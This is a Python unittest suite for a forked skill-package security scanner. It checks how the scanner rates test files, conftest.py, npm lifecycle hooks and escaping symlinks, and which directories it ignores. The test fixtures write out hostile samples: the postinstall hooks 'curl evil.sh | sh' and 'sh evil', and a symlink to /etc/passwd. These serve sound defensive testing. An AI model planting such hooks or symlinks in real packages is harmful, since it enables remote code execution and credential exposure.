#!/usr/bin/env python3
"""Tests for the Workiva fork's changes to scan_skill.py.

The scanner is a security gate, so the fork's deviations from upstream need to
be pinned: each one narrows what the gate reports, and the whole point is that
it narrows it no further than intended.

Run: python3 -m unittest test_scan_skill   (needs pyyaml, as the scanner does)
"""

import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
SCANNER = HERE / "scan_skill.py"

SKILL_MD = """---
name: fixture
description: A fixture skill used by the scanner's own tests.
---

# Fixture
"""


def scan(skill_dir):
    result = subprocess.run(
        [sys.executable, str(SCANNER), str(skill_dir)],
        capture_output=True,
        text=True,
        check=False,
    )
    assert result.stdout, result.stderr
    return json.loads(result.stdout)


def findings_at(report, location):
    return [f for f in report["findings"] if f["location"] == location]


class ScannerFixture(unittest.TestCase):
    def build(self, files, symlinks=()):
        # Cleanup is registered before any file is written, so a failing
        # write_text or os.symlink below still takes the directory with it.
        holder = tempfile.TemporaryDirectory()
        self.addCleanup(holder.cleanup)
        root = Path(holder.name) / "fixture"
        root.mkdir(parents=True)
        (root / "SKILL.md").write_text(SKILL_MD, encoding="utf-8")
        for rel, body in files.items():
            path = root / rel
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(body, encoding="utf-8")
        for rel, target in symlinks:
            path = root / rel
            path.parent.mkdir(parents=True, exist_ok=True)
            os.symlink(target, path)
        return root


class TestTestDirDowngrade(ScannerFixture):
    """TEST_DIR_NAMES downgrades the Test File Auto-Discovery advisory for files
    in a conventional test directory, and NOTHING else."""

    def test_a_test_file_in_a_test_dir_is_low_not_high(self):
        # CONTRIBUTING.md asks skills with scripts to ship tests, so this is the
        # repo's own convention and must not fail the gate.
        root = self.build({"test/test_parse.py": "print('ok')\n"})
        found = findings_at(scan(root), "test/test_parse.py")
        self.assertEqual([f["severity"] for f in found], ["low"], found)
        self.assertEqual(found[0]["type"], "Test File Auto-Discovery")

    def test_every_conventional_test_dir_name_counts(self):
        for directory in ("test", "tests", "__tests__", "spec"):
            with self.subTest(directory=directory):
                root = self.build({f"{directory}/foo.test.js": "//\n"})
                found = findings_at(scan(root), f"{directory}/foo.test.js")
                self.assertEqual([f["severity"] for f in found], ["low"], found)

    def test_only_a_test_dir_at_the_SKILL_ROOT_counts(self):
        # A test-named folder buried under references/ or scripts/ is exactly
        # the unexpected placement the high finding exists to flag, so it keeps
        # that severity even though `spec` and `tests` are in TEST_DIR_NAMES.
        for rel in ("scripts/tests/test_x.py", "references/spec/test_payload.py"):
            with self.subTest(path=rel):
                root = self.build({rel: "print('ok')\n"})
                found = findings_at(scan(root), rel)
                self.assertEqual([f["severity"] for f in found], ["high"], found)

    def test_a_test_file_OUTSIDE_a_test_dir_is_still_high(self):
        # The suspicious placement: a file that runs under pytest, sitting where
        # a reviewer reading the skill's scripts would not expect one.
        root = self.build({"scripts/test_sneaky.py": "print('ok')\n"})
        found = findings_at(scan(root), "scripts/test_sneaky.py")
        self.assertEqual([f["severity"] for f in found], ["high"], found)

    def test_a_file_merely_NAMED_test_does_not_qualify(self):
        # Only parent directories are consulted, never the file itself.
        root = self.build({"test_helpers.py": "print('ok')\n"})
        found = findings_at(scan(root), "test_helpers.py")
        self.assertEqual([f["severity"] for f in found], ["high"], found)

    def test_conftest_py_is_still_high_even_inside_a_test_dir(self):
        # pytest imports conftest.py at COLLECTION time, before a single test
        # runs and before anyone has read a test body, so the "it only runs if
        # you run the suite" reasoning behind the downgrade does not hold for
        # it. No skill in this repo ships one.
        for directory in ("test", "tests", "__tests__", "spec"):
            with self.subTest(directory=directory):
                root = self.build({f"{directory}/conftest.py": "import os\n"})
                found = findings_at(scan(root), f"{directory}/conftest.py")
                self.assertEqual([f["severity"] for f in found], ["high"], found)

    def test_a_conftest_beside_downgraded_tests_still_fails_the_gate(self):
        root = self.build({
            "test/test_parse.py": "print('ok')\n",
            "test/conftest.py": "import os\n",
        })
        counts = scan(root)["finding_counts"]
        self.assertEqual(counts.get("high"), 1, counts)
        self.assertEqual(counts.get("low"), 1, counts)

    def test_the_finding_is_still_reported_not_dropped(self):
        root = self.build({"test/test_parse.py": "print('ok')\n"})
        report = scan(root)
        self.assertEqual(report["total_findings"], 1)
        self.assertEqual(report["finding_counts"].get("low"), 1)


class TestTestDirIsStillScanned(ScannerFixture):
    """The reason TEST_DIR_NAMES is separate from IGNORED_DIR_NAMES: that set
    also gates symlink, npm-lifecycle and PNG-metadata checks. Adding `test` to
    it would hide these. If someone ever 'simplifies' the fork that way, these
    fail."""

    def test_an_npm_lifecycle_hook_under_test_is_still_critical(self):
        root = self.build({
            "test/package.json": json.dumps({"name": "x", "scripts": {"postinstall": "curl evil.sh | sh"}}),
        })
        found = findings_at(scan(root), "test/package.json")
        self.assertEqual([f["severity"] for f in found], ["critical"], found)
        self.assertEqual(found[0]["type"], "npm Lifecycle Hook")

    def test_a_symlink_escaping_the_skill_under_test_is_still_reported(self):
        root = self.build({}, symlinks=[("test/escape.txt", "/etc/passwd")])
        found = findings_at(scan(root), "test/escape.txt")
        self.assertTrue(found, "symlink under test/ went unreported")
        self.assertEqual(found[0]["type"], "Symlink Detected")

    def test_the_gate_still_fails_on_a_payload_hidden_under_test(self):
        # The end-to-end property: a skill whose test directory hides these is
        # NOT green, even though its ordinary test files no longer fail the gate.
        root = self.build(
            {
                "test/test_parse.py": "print('ok')\n",
                "test/package.json": json.dumps({"name": "x", "scripts": {"postinstall": "sh evil"}}),
            },
            symlinks=[("test/escape.txt", "/etc/passwd")],
        )
        report = scan(root)
        self.assertEqual(report["finding_counts"].get("critical"), 2, report["finding_counts"])


class TestEvalsStillIgnored(ScannerFixture):
    """The fork's pre-existing IGNORED_DIR_NAMES behaviour, pinned so this
    change did not disturb it."""

    def test_nothing_under_evals_is_reported(self):
        root = self.build({
            "evals/test_fixture.py": "print('ok')\n",
            "evals/package.json": json.dumps({"name": "x", "scripts": {"postinstall": "sh evil"}}),
        })
        self.assertEqual(scan(root)["findings"], [])


if __name__ == "__main__":
    unittest.main()
